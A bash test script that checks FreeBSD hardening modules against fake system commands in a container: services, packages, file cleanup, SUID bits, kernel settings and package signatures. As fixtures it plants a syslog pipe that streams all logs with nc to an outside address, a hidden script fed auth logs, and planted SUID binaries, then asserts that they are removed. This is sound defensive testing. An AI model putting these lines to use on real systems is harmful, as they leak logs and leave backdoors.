#!/usr/bin/env bash
# The FreeBSD modules 50, 60, 70, 80, 90 and 120 on a stand-in FreeBSD: what the README requires must survive them (inetd and NFS
# helpers, packages with another name, a package installed in the same run, kept folders, live site data, the generated
# passwords, sudo while the package database is locked), and settings read from a second file or in another spelling must not
# pass as OK. It proves the logic, not FreeBSD itself. Runs as root in a container (tests/run-tests.sh).
if (( EUID != 0 )); then echo "freebsd-required: needs root - tests/run-tests.sh runs it in a container"; exit 0; fi
if [[ ! -f /.dockerenv && ! -f /run/.containerenv && ${CP_TEST_SANDBOX:-} != 1 ]]; then echo "freebsd-required: only in a container"; exit 0; fi
REPO=$(cd "$(dirname "$0")/../.." && pwd)
pass=0 fail=0
eq() { if [[ $2 == "$3" ]]; then pass=$((pass+1)); else fail=$((fail+1)); echo "FAIL $1: want '$2' got '$3'"; fi; }
W=$(mktemp -d /root/qa.XXXXXX); cp -r "$REPO/." "$W/r"; F=$W/fake; mkdir -p "$F" "$W/svc"
for u in anna; do useradd -m -s /bin/bash $u; done; getent group wheel >/dev/null || groupadd wheel
command -v file >/dev/null || { apt-get -qq update; apt-get -qq install -y file; } >/dev/null 2>&1

# ---------- the stand-in commands ----------
sh_() { printf '#!/bin/bash\n%s\n' "$2" >"$F/$1"; chmod 755 "$F/$1"; }
sh_ uname 'case ${1:-} in -r) echo 15.0-RELEASE ;; -m) echo amd64 ;; *) echo FreeBSD ;; esac'
sh_ freebsd-version 'echo 15.0-RELEASE'
sh_ stat '[[ $1 == -f ]] || exec /usr/bin/stat "$@"; f=$2; shift 2; [[ -e $1 || -L $1 ]] || exit 1
m=$(/usr/bin/stat -c %a "$1"); m=$(printf %o $(( 8#$m & 8#777 ))); g=$(/usr/bin/stat -c %G "$1"); [[ $g == root ]] && g=wheel
f=${f//%Lp/$m}; f=${f//%Su/$(/usr/bin/stat -c %U "$1")}; f=${f//%Sg/$g}; f=${f//%Sf/-}; f=${f//%Sp/$(/usr/bin/stat -c %A "$1")}
f=${f//%Sm/date}; f=${f//%m/$(/usr/bin/stat -c %Y "$1")}; f=${f//%c/$(/usr/bin/stat -c %Y "$1")}; f=${f//%z/$(/usr/bin/stat -c %s "$1")}; echo "$f"'
sh_ sysrc 'f=/etc/rc.conf; [[ $1 == -f ]] && { f=$2; shift 2; }; k=${1%%=*}; touch "$f"; grep -v "^$k=" "$f" >"$f.t"; echo "$k=\"${1#*=}\"" >>"$f.t"; cat "$f.t" >"$f"; rm -f "$f.t"'
sh_ service "S=$W/svc"'; [[ $1 == -* ]] && exit 0; n=$1; [[ -e /etc/rc.d/$n || -e /usr/local/etc/rc.d/$n ]] || exit 1; v=${n//-/_}_enable; [[ $n == nfsd ]] && v=nfs_server_enable
case $2 in rcvar) echo "# $n"; echo "$v=\"\"" ;; enabled) grep -Eqi "^$v=\"*(yes|true|on|1)" /etc/rc.conf ;; onestatus|status) [[ -e $S/$n ]] ;; start|onestart|restart) touch "$S/$n" ;; onestop|stop) rm -f "$S/$n" ;; esac'
sh_ sysctl 'S='"$W/sysctl"'; [[ $1 == -n ]] && { shift; l=$(grep "^$1=" "$S") || exit 1; echo "${l#*=}"; exit 0; }
k=${1%%=*}; grep -q "^$k=" "$S" || exit 1; sed -i "s|^$k=.*|$1|" "$S"'
# packages: "name file" lines; a locked database answers nothing
sh_ pkg 'D='"$W/pkgs"'; [[ -e '"$W/locked"' ]] && { echo "pkg: Cannot get a read lock on a database" >&2; exit 75; }
case $1 in
query) shift; if [[ $1 == -a && $2 == %Fp ]]; then cut -d" " -f2 "$D"; elif [[ $1 == -g ]]; then cut -d" " -f1 "$D" | sort -u | while read -r n; do [[ $n == $3 ]] && echo "$n"; done; fi ;;
which) l=$(grep " $3\$" "$D" | head -1); [[ -n $l ]] && echo "${l%% *}-1.0" ;;
info) grep -q "^$3 " "$D"; exit ;;
install) shift; for p; do [[ $p == -* ]] && continue; echo "$p /usr/local/etc/rc.d/$p" >>"$D"; printf "#!/bin/sh\n" >/usr/local/etc/rc.d/$p; chmod 555 /usr/local/etc/rc.d/$p; done ;;
delete) [[ $2 == -y ]] && sed -i "/^$3 /d" "$D" ;;
esac; exit 0'
sh_ mount '[[ $1 == -p ]] && cat '"$W/mounts"
for c in sockstat kldstat chflags cap_mkdb jls zfs ifconfig freebsd-update accton pgrep; do sh_ $c 'exit '"$([[ $c == pgrep ]] && echo 1 || echo 0)"; done
cp "$F"/* /sbin/          # the library puts /sbin first in PATH
printf 'dev / zfs rw 0 0\ndev /dev/shm zfs rw 0 0\nproc /proc procfs rw 0 0\n' >"$W/mounts"
mkdir -p /etc/rc.d /usr/local/etc/rc.d /usr/local/libexec /usr/local/sbin /usr/local/bin /etc/rc.conf.d /etc/zfs /boot/loader.conf.d /etc/pkg /usr/local/www /usr/local/etc /tftpboot /srv/data
: >/usr/local/sbin/pkg; chmod 755 /usr/local/sbin/pkg
rcd() { local s; for s in "${@:2}"; do printf '#!/bin/sh\n' >$1/$s; chmod 555 $1/$s; done; }
ex() { [[ -e $1 ]] && echo there || echo gone; }; mode() { /usr/bin/stat -c %a "$1"; }; val() { grep "^$1=" "$2" | tail -1 | cut -d= -f2 | tr -d '"'; }
run() { # module mode [out]
  (cd "$W/r/freebsd" && CP_PKG_WAIT=0 CP_ALLOW_NON_FREEBSD=1 CP_ASSUME_YES=1 timeout 100 bash ./$1.sh --$2 </dev/null) >"$W/${3:-out}" 2>&1
  local l; l=$(grep -E '\.sh: line [0-9]+: ' "$W/${3:-out}" | head -2); [[ -z $l ]] || eq "$1: no shell error" "" "$l"; }
conf() { grep -v '^CURRENT_USER=\|^FORENSICS_DONE=' "$REPO/freebsd/config.conf.example" >"$W/r/freebsd/config.conf"
  printf 'CURRENT_USER="me"\nFORENSICS_DONE="yes"\nAUTHORIZED_ADMINS=(me)\nAUTHORIZED_USERS=(anna)\nFREEBSD_UPDATE="no"\nPKG_UPGRADE="no"\nPKG_AUDIT="no"\n' >>"$W/r/freebsd/config.conf"; printf '%s\n' "$@" >>"$W/r/freebsd/config.conf"; }
has() { grep -c -- "$1" "$W/${2:-out}"; }

# ---------- 50 and 60: services ----------
rcd /etc/rc.d sshd syslogd ntpd nfsd rpcbind mountd statd lockd inetd ftpd rwho; rcd /usr/local/etc/rc.d xrdp xrdp-sesman transmission
for s in sshd syslogd nfsd rpcbind mountd statd lockd xrdp xrdp-sesman transmission inetd rwho; do touch "$W/svc/$s"; done
: >/usr/local/libexec/telnetd; mkdir -p /usr/libexec; : >/usr/libexec/tftpd; chmod 755 /usr/libexec/tftpd; : >/usr/bin/nc
cat >"$W/pkgs" <<E
FreeBSD-runtime /bin/sh
FreeBSD-runtime /usr/libexec/tftpd
FreeBSD-netcat /usr/bin/nc
rsyslogger /usr/local/bin/logfeed
freebsd-telnetd /usr/local/libexec/telnetd
transmission-daemon /usr/local/etc/rc.d/transmission
transmission-daemon /usr/local/bin/transmission-daemon
transmission-gtk /usr/local/bin/transmission-gtk
xrdp /usr/local/etc/rc.d/xrdp
xrdp /usr/local/etc/rc.d/xrdp-sesman
hydra /usr/local/bin/hydra
E
printf 'sshd_enable="YES"\nsyslogd_enable="FALSE"\nnfs_server_enable="TRUE"\nrpcbind_enable="YES"\nmountd_enable="YES"\nxrdp_enable="YES"\nrwho_enable="YES"\ntransmission_enable="YES"\n' >/etc/rc.conf
echo 'weak_mountd_authentication="TRUE"' >/etc/rc.conf.d/mountd
printf 'tftp\tdgram\tudp\twait\troot\t/usr/libexec/tftpd\ttftpd -lw -s /tftpboot\ntelnet\tstream\ttcp\tnowait\troot\t/usr/local/libexec/telnetd\ttelnetd\nlogin\tstream\ttcp\tnowait\troot\t/usr/libexec/rlogind\trlogind\n' >/etc/inetd.conf
mkdir -p /var/tmp/.x; : >/var/tmp/.x/collect; echo '*.* /var/log/messages' >/etc/syslog.conf
printf 'auth.*\t|/bin/sh /var/tmp/.x/collect\n*.*\t|exec /usr/bin/nc 203.0.113.9 5140\nmail.*\t|/bin/sh -c "cat >>/var/log/mail.copy"\n*.*\t|exec /usr/bin/nc 127.0.0.1 5140\n*.err\t|/usr/local/bin/logfeed\n' >>/etc/syslog.conf
printf '/srv/data /srv/tools -alldirs,maproot=root 192.0.2.5\n' >/etc/exports; echo '/tank/x -mapall=root 192.0.2.5' >/etc/zfs/exports
conf 'REQUIRED_SERVICES=(sshd nfs xrdp nginx tftpd telnetd transmission)' 'INSTALL_PACKAGES=(nginx)' 'INETD_KEEP=(tftp)' 'NFS_EXPORTS=(/srv/data)'
md5sum /etc/rc.conf /etc/inetd.conf /etc/syslog.conf /etc/exports >"$W/s"; run 50-services audit; eq "audit changes nothing" "" "$(md5sum /etc/rc.conf /etc/inetd.conf /etc/syslog.conf /etc/exports | diff "$W/s" -)"
run 50-services apply o50; run 60-software apply o60
for s in rpcbind mountd statd lockd nfsd xrdp xrdp-sesman inetd nginx transmission; do eq "$s still runs" there "$(ex "$W/svc/$s")"; done
eq "a service nobody requires goes" gone "$(ex "$W/svc/rwho")"
eq "switches" "YES YES YES YES YES" "$(val rpcbind_enable /etc/rc.conf) $(val mountd_enable /etc/rc.conf) $(val xrdp_sesman_enable /etc/rc.conf) $(val inetd_enable /etc/rc.conf) $(val nginx_enable /etc/rc.conf)"
eq "syslogd_enable=FALSE is off" YES "$(val syslogd_enable /etc/rc.conf)"; eq "rc.conf.d/mountd" NO "$(val weak_mountd_authentication /etc/rc.conf.d/mountd)"
eq "inetd: required lines stay, tftp without -w, rlogin off" "tftpd -l -s /tftpboot|telnetd" "$(grep -v '^#' /etc/inetd.conf | cut -f7 | paste -sd'|' -)"
eq "syslog pipes: script from no package and nc to another machine go" "mail.*|*.*|*.err" "$(grep '^[^#]*|' /etc/syslog.conf | cut -f1 | paste -sd'|' -)"
eq "exports" "/srv/data -alldirs,maproot=nobody 192.0.2.5" "$(cat /etc/exports)"; eq "zfs share reported" 1 "$(has 'REPORT.*/etc/zfs/exports.*tank/x' o50)"
eq "packages of required services stay, others go" "FreeBSD-netcat FreeBSD-runtime freebsd-telnetd nginx rsyslogger transmission-daemon xrdp" "$(cut -d' ' -f1 "$W/pkgs" | sort -u | paste -sd' ' -)"
run 50-services apply; eq "50: second run" 0 "$(has '\[CHANGED\]')"
# ftp from inetd while rc.d/ftpd is off: that one is not started as well; syslogd is off because syslog-ng keeps the logs
printf 'ftp\tstream\ttcp\tnowait\troot\t/usr/libexec/ftpd\tftpd -l\n' >/etc/inetd.conf; : >/usr/libexec/ftpd; echo 'FreeBSD-runtime /usr/libexec/ftpd' >>"$W/pkgs"
rcd /usr/local/etc/rc.d syslog-ng; echo 'syslog_ng_enable="YES"' >>/etc/rc.conf; sysrc syslogd_enable=NO
conf 'REQUIRED_SERVICES=(sshd ftpd)'; run 50-services apply; run 120-updates apply o120
eq "ftp served by inetd: no second daemon" "gone there -" "$(ex "$W/svc/ftpd") $(ex "$W/svc/inetd") $(val ftpd_enable /etc/rc.conf)-"
eq "syslogd stays off next to syslog-ng" NO "$(val syslogd_enable /etc/rc.conf)"
rm -f "$W/svc/inetd"; touch "$W/svc/ftpd"; echo 'ftpd_enable="YES"' >>/etc/rc.conf; rm /etc/inetd.conf
conf 'REQUIRED_SERVICES=(sshd ftp)'; run 50-services apply; eq "required ftp: the ftpd of the base system stays on" "there YES" "$(ex "$W/svc/ftpd") $(val ftpd_enable /etc/rc.conf)"
rm -f "$W/svc/ftpd" /usr/local/etc/rc.d/syslog-ng; sysrc ftpd_enable=NO; sysrc syslog_ng_enable=NO; sysrc syslogd_enable=YES
rm -rf /etc/inetd.conf /var/tmp/.x /etc/zfs/exports

# ---------- 70: files ----------
S=/root/cp-state; mkdir -p $S /root/cp-backup/r1/etc /home/shared/training /home/shared/clients /usr/local/www/{cloud/data,shop/ssl,pma/sql} /home/anna/x
printf '2026-01-02 10:00:00  dagny:x1234567\n2026-01-02 10:00:01  ferris:y1234567\n' >$S/generated-passwords.txt
printf 'a:*:0:0::0:0:x:/root:/bin/sh\nb: xxxxxx\nc: yyyyyy\n' >/root/cp-backup/r1/etc/master.passwd; printf 'me:\\\n\t:charset=UTF-8:\\\n\t:lang=en_US.UTF-8:\nx: yyyy\n' >/home/anna/.login_conf
printf 'mail: anna / secret12\nbank: anna / secret34\n' >/home/anna/x/passwords.txt; printf 'name,phone,email\na,1,b\n' | tee /home/shared/clients/contacts.csv >/home/anna/x/people.csv
: >/home/shared/training/a.mp4; : >/home/anna/x/b.mp3; ln -sfn /home /usr/home; mkdir -p /home/shared/radio; : >/home/shared/radio/c.mp3
for f in cloud/data/cloud.db shop/.env shop/ssl/site.key pma/sql/create_tables.sql shop/dump.sql shop/old.zip; do echo x >/usr/local/www/$f; done
echo 'phpMyAdmin /usr/local/www/pma/sql/create_tables.sql' >>"$W/pkgs"
conf 'MEDIA_KEEP_PATHS=(/usr/local/www /home/shared/training/ /usr/home/shared/radio /home/shared/clients)'
run 70-media apply
eq "the scripts' own files" "there there" "$(ex $S/generated-passwords.txt) $(ex /root/cp-backup/r1/etc/master.passwd)"; eq ".login_conf" there "$(ex /home/anna/.login_conf)"
eq "a real password list, media and personal data go" "gone gone gone" "$(ex /home/anna/x/passwords.txt) $(ex /home/anna/x/b.mp3) $(ex /home/anna/x/people.csv)"
eq "kept folders: trailing slash, /usr/home, CSV" "there there there" "$(ex /home/shared/training/a.mp4) $(ex /home/shared/radio/c.mp3) $(ex /home/shared/clients/contacts.csv)"
eq "a list of people in a kept folder is reported" 1 "$(has 'REPORT.*: /home/shared/clients/contacts.csv')"
for f in cloud/data/cloud.db shop/.env shop/ssl/site.key pma/sql/create_tables.sql; do eq "web root: $f" there "$(ex /usr/local/www/$f)"; done
eq "web root: dump and archive" "gone gone" "$(ex /usr/local/www/shop/dump.sql) $(ex /usr/local/www/shop/old.zip)"; eq "web root: the others are reported" 3 "$(has 'REPORT.*in a web root: ')"

# ---------- 80: permissions ----------
useradd -r -M -d /home/ftp -s /usr/sbin/nologin ftp 2>/dev/null; mkdir -p /home/ftp/pub /home/open; chmod 755 /home/ftp /home/anna; chmod 777 /home/open
for f in /usr/local/bin/sudo /usr/local/bin/planted /dev/shm/.h; do cp /bin/true $f; chmod 4755 $f; done; echo 'sudo /usr/local/bin/sudo' >>"$W/pkgs"
J=/srv/jail; mkdir -p $J/bin $J/usr/bin $J/etc/rc.d; cp /bin/true $J/bin/sh; cp /bin/true $J/usr/bin/su; chmod 4755 $J/usr/bin/su
conf; touch "$W/locked"; run 80-permissions apply; rm "$W/locked"
eq "locked package database: no bit is removed" "4755 4755" "$(mode /usr/local/bin/sudo) $(mode /usr/local/bin/planted)"; eq "... and it is reported" 1 "$(has 'REPORT.*package database cannot be read')"
run 80-permissions apply
eq "SUID: sudo stays, the planted file and the one on another file system go, a jail's su stays" "4755 755 755 4755" "$(mode /usr/local/bin/sudo) $(mode /usr/local/bin/planted) $(mode /dev/shm/.h) $(mode $J/usr/bin/su)"
eq "homes: a person's is closed, the FTP folder stays open, others cannot write" "750 755 775" "$(mode /home/anna) $(mode /home/ftp) $(mode /home/open)"

# ---------- 90: kernel settings ----------
printf '%s\n' security.bsd.see_other_uids=1 net.inet6.ip6.accept_rtadv=1 net.inet.ip.forwarding=1 kern.elf64.allow_wx=1 >"$W/sysctl"
echo 'security.bsd.see_other_uids=1' >/etc/sysctl.conf.local; printf 'hw.ibrs_disable = "1"\nkern.elf64.aslr.enable = "0"\n' >/boot/loader.conf
printf 'ifconfig_em0_ipv6="inet6 accept_rtadv"\n' >>/etc/rc.conf; echo 'gateway_enable="YES"' >/etc/rc.conf.d/routing; rcd /etc/rc.d blocklistd blacklistd
rcd /usr/local/etc/rc.d tomcat9; conf 'REQUIRED_SERVICES=(sshd tomcat9)'; run 90-sysctl apply
eq "W^X stays off for a required Java service" "kern.elf64.allow_wx=1 0" "$(grep allow_wx "$W/sysctl") $(grep -c allow_wx /etc/sysctl.conf)"; eq "... and is reported" 1 "$(has 'REPORT.*allow_wx.*tomcat9')"
eq "sysctl.conf.local" security.bsd.see_other_uids=0 "$(cat /etc/sysctl.conf.local)"
eq "loader.conf lines with blanks" "0 0 1" "$(val hw.ibrs_disable /boot/loader.conf) $(grep -c 'enable = "0"\|disable = "1"' /boot/loader.conf) $(val kern.elf64.aslr.enable /boot/loader.conf)"
eq "router advertisements on an interface" 1 "$(has 'REPORT.*ifconfig_em0_ipv6')"; eq "rc.conf.d/routing" NO "$(val gateway_enable /etc/rc.conf.d/routing)"
eq "blocklistd is the name on 15" "YES -" "$(val blocklistd_enable /etc/rc.conf) $(val blacklistd_enable /etc/rc.conf)-"; eq "what it lacks is reported" 1 "$(has 'REPORT.*blocks nobody yet')"
run 90-sysctl apply; eq "90: second run" 0 "$(has '\[CHANGED\]')"
conf 'REQUIRED_SERVICES=(sshd)'; run 90-sysctl apply; eq "W^X on when nothing needs it" "kern.elf64.allow_wx=0" "$(grep allow_wx "$W/sysctl")"
# A kernel told to give programs an executable stack kills every program once W^X is on: nxstack goes to 1 first.
printf '%s\n' kern.elf64.nxstack=0 kern.elf64.allow_wx=1 kern.elf32.nxstack=0 kern.elf32.allow_wx=1 >"$W/sysctl"; printf 'kern.elf64.nxstack=0\n' >/etc/sysctl.conf
conf 'REQUIRED_SERVICES=(sshd)'; run 90-sysctl apply
eq "executable stack off before W^X on" "nxstack allow_wx" "$(grep -E 'CHANGED.*kern\.elf64\.(nxstack|allow_wx)=' "$W/out" | grep -oE 'elf64\.(nxstack|allow_wx)=' | sed 's/elf64\.//; s/=//' | uniq | tr '\n' ' ' | sed 's/ $//')"
eq "... in the kernel and at the next start" "1 0 1 0 1 0" "$(for k in kern.elf64.nxstack kern.elf64.allow_wx kern.elf32.nxstack kern.elf32.allow_wx; do val $k "$W/sysctl"; done | tr '\n' ' ')$(val kern.elf64.nxstack /etc/sysctl.conf) $(val kern.elf64.allow_wx /etc/sysctl.conf)"

# ---------- 120: updates ----------
printf 'security_status_chksetuid_enable="YES"\nsecurity_status_chksetuid_period="NO"\nsecurity_status_loginfail_enable="YES"\nsecurity_status_loginfail_period="weekly"\ndaily_output="/dev/null"\n' >/etc/periodic.conf
printf 'security_status_chkuid0_enable="NO"\ndaily_local="/opt/nightly"\n' >/usr/local/etc/periodic.conf
cat >/etc/pkg/FreeBSD.conf <<'E'
FreeBSD-ports: {
  url: "pkg+https://pkg.FreeBSD.org/${ABI}/quarterly",
  mirror_type: "srv",
  fingerprints: "/usr/share/keys/pkg",
  enabled: yes
}
FreeBSD-base: { url: "pkg+https://pkg.FreeBSD.org/${ABI}/base_release_1", SIGNATURE_TYPE: "NONE", enabled: yes }
E
echo 'extra: { "url": "http://packages.example.invalid/x", "signature_type": "none" }' >/etc/pkg/Extra.conf; mkdir -p /usr/local/etc/pkg/repos; echo 'FreeBSD-ports: { enabled: yes }' >/usr/local/etc/pkg/repos/a.conf
rm -f "$W/svc/nginx"; conf 'REQUIRED_SERVICES=(sshd nginx)'; run 120-updates apply
eq "check with _period NO, one in the file read last" "daily YES" "$(val security_status_chksetuid_period /etc/periodic.conf) $(val security_status_chkuid0_enable /usr/local/etc/periodic.conf)"
eq "weekly check reported" 1 "$(has 'REPORT.*loginfail_period=weekly')"; eq "daily_local in the file read last" "" "$(val daily_local /usr/local/etc/periodic.conf)"; eq "/dev/null output" root "$(val daily_output /etc/periodic.conf)"
eq "signatures on in both blocks" 2 "$(grep -c 'signature_type: "fingerprints"' /etc/pkg/FreeBSD.conf)"; eq "keys of the base repository" 1 "$(grep -c 'base.*fingerprints: "/usr/share/keys/pkgbase-${VERSION_MAJOR}"' /etc/pkg/FreeBSD.conf)"
eq "outside repository: reported, unsigned and unknown" 2 "$(has 'REPORT.*Extra.conf.*repository extra')"; eq "the stock servers are not called unknown" 0 "$(has 'REPORT.*FreeBSD.conf.*not pkg.FreeBSD.org')"
eq "a required service that was down at the end is started" there "$(ex "$W/svc/nginx")"
run 120-updates apply; eq "120: second run" 0 "$(has '\[CHANGED\]')"

# ---------- names as a README writes them ----------
rcd /usr/local/etc/rc.d rsyncd dovecot squid lighttpd; for x in rsyncd dovecot squid lighttpd; do touch "$W/svc/$x"; done
for x in rsyncd dovecot squid lighttpd; do echo "${x}_enable=\"YES\"" >>/etc/rc.conf; done; printf 'dovecot /usr/local/etc/rc.d/dovecot\nsquid /usr/local/etc/rc.d/squid\nlighttpd /usr/local/etc/rc.d/lighttpd\n' >>"$W/pkgs"
sh_ pkg.real "$(tail -n +2 /sbin/pkg)"; cp "$F/pkg.real" /sbin/pkg.real; sh_ pkg '[[ $1 == query && $2 == %c ]] && { case $3 in dovecot) echo "Secure, fast and powerful IMAP and POP3 server" ;; squid) echo "HTTP Caching Proxy" ;; esac; exit 0; }; exec /sbin/pkg.real "$@"'; cp "$F/pkg" /sbin/pkg
conf 'REQUIRED_SERVICES=(sshd rsync imap)'; run 50-services apply
eq "required rsync: rsyncd stays on" "there YES" "$(ex "$W/svc/rsyncd") $(val rsyncd_enable /etc/rc.conf)"
eq "a name that is no script: what it may mean stays on and is named, the rest goes" "there gone gone 1" "$(ex "$W/svc/dovecot") $(ex "$W/svc/squid") $(ex "$W/svc/lighttpd") $(has "REPORT.*dovecot is left on: REQUIRED_SERVICES has 'imap'")"
conf 'REQUIRED_SERVICES=(sshd rsync imap)' 'DISABLE_SERVICES=(dovecot)'; run 50-services apply; eq "... unless the config switches it off" gone "$(ex "$W/svc/dovecot")"
# The base agent bsnmpd answers where the README says "snmpd": without net-snmp it is the agent that is meant.
rcd /etc/rc.d bsnmpd; touch "$W/svc/bsnmpd"; echo 'bsnmpd_enable="YES"' >>/etc/rc.conf
conf 'REQUIRED_SERVICES=(sshd snmpd)'; run 50-services apply
eq "required snmpd without a script of its own: bsnmpd stays on" "there YES 0" "$(ex "$W/svc/bsnmpd") $(val bsnmpd_enable /etc/rc.conf) $(has 'disable and stop bsnmpd')"
conf 'REQUIRED_SERVICES=(sshd)'; run 50-services apply; eq "... and goes when nothing asks for it" gone "$(ex "$W/svc/bsnmpd")"
(( fail )) && grep -hE 'CHANGED|ERROR' "$W"/o* | cut -c1-200 | head -60
echo "freebsd-required: $pass passed, $fail failed"; (( fail == 0 ))
